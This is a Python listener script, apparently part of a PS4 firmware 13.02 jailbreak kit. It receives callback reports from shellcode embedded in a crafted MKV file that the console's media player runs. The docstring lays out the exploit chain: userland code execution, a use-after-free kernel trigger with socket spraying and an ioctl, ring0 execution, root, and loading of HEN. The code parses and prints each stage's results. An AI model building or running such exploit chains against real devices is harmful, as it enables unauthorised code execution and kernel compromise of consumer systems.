#!/usr/bin/env python3
"""
listener_1302.py -- PC-side TCP listener for the 13.02 media-player test kit.

The MKV shellcode connects back to this listener and reports what happened
on the console. Run it BEFORE playing each test file:

    python3 listener_1302.py [--port 9091]

The PC and the PS4 console must be on the same network, and the IP you gave
to gen_mkv_1302.py --ip must be this PC's LAN address.

What the lines mean:
  MP132 ...            STAGE 1 hit -- the console executed our code.
                       Prints the spray base the file was built for and the
                       mmap result (should be a valid address, not -1).
  S1..S8 lines         STAGE 2 progress report from the kernel experiment:
    S1  work buffer mapped, PC connected        (userland code exec confirmed)
    S2  kpatch blob buffers armed
    S2b kpatch.bin loaded from the USB stick
    S3  dynlib list read
    S4  UAF trigger sequence starting
    S4a 20 /dev/apm clones held open
    S4b CPU pin attempted
    S4c 126 UDP sockets opened
    S4d hole freed + reclaim sprayed
    S4e ioctl trigger fired, console SURVIVED
    S5  no ring0 magic - uaf did not fire   <-- kernel bug absent on 13.02
    S5  RING0 MAGIC SEEN                    <-- KERNEL CODE EXECUTION
    S6  still not root / uid 0 - jailbreak landed
    S7  hen.bin read, calling entry
    S8  hen returned - check the console screen
"""
import argparse, socket, struct, sys, datetime

MAGIC_DIAG = 0x3332504d31303332

def ts():
    return datetime.datetime.now().strftime("%H:%M:%S")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=9091)
    args = ap.parse_args()

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", args.port))
    srv.listen(1)
    print(f"[{ts()}] listener on 0.0.0.0:{args.port} -- play the test MKV now")
    print(f"[{ts()}] (Ctrl-C to stop)")
    print()

    while True:
        try:
            conn, addr = srv.accept()
        except KeyboardInterrupt:
            print("\n[*] stopped")
            return
        print(f"[{ts()}] === CONNECTION from {addr[0]} ===")
        conn.settimeout(5)
        data = b""
        try:
            while True:
                chunk = conn.recv(4096)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
        conn.close()

        if not data:
            print("    (connected but sent nothing)")
            print()
            continue

        # stage-1 diag report is exactly 36 bytes starting with the magic
        if len(data) == 36 and struct.unpack_from("<Q", data, 0)[0] == MAGIC_DIAG:
            magic, base, mmap_res, marker = struct.unpack_from("<QQQQ", data, 0)
            print(f"    *** STAGE 1 HIT -- the console executed our code ***")
            print(f"    report magic : 0x{magic:016x}  (MP132)")
            print(f"    spray base   : 0x{base:016x}  <-- this file's guess")
            print(f"    mmap result  : 0x{mmap_res:016x}  "
                  + ("OK" if mmap_res != 0xffffffffffffffff else "FAILED"))
            print(f"    marker       : 0x{marker:016x}  (0x1337 expected)")
            print()
            print("    VERDICT: the 13.02 Media Player runs attacker code from")
            print("    a crafted MKV. Your console IS reachable through the")
            print("    media player. Stage 2 (final) tests how far it goes.")
            print()
            continue

        # stage-2: plain-text progress lines
        try:
            text = data.decode("ascii", errors="replace")
        except Exception:
            text = repr(data)
        for line in text.splitlines():
            line = line.strip()
            if line:
                print(f"    {line}")
        print()
        if "RING0 MAGIC SEEN" in text:
            print("    *** KERNEL CODE EXECUTION ON 13.02 via media player ***")
        if "uid 0 - jailbreak landed" in text:
            print("    *** JAILBREAK LANDED -- HEN should be on the screen ***")
        if "S8: hen returned" in text:
            print("    *** FULL CHAIN COMPLETED ***")
        print()

if __name__ == "__main__":
    main()
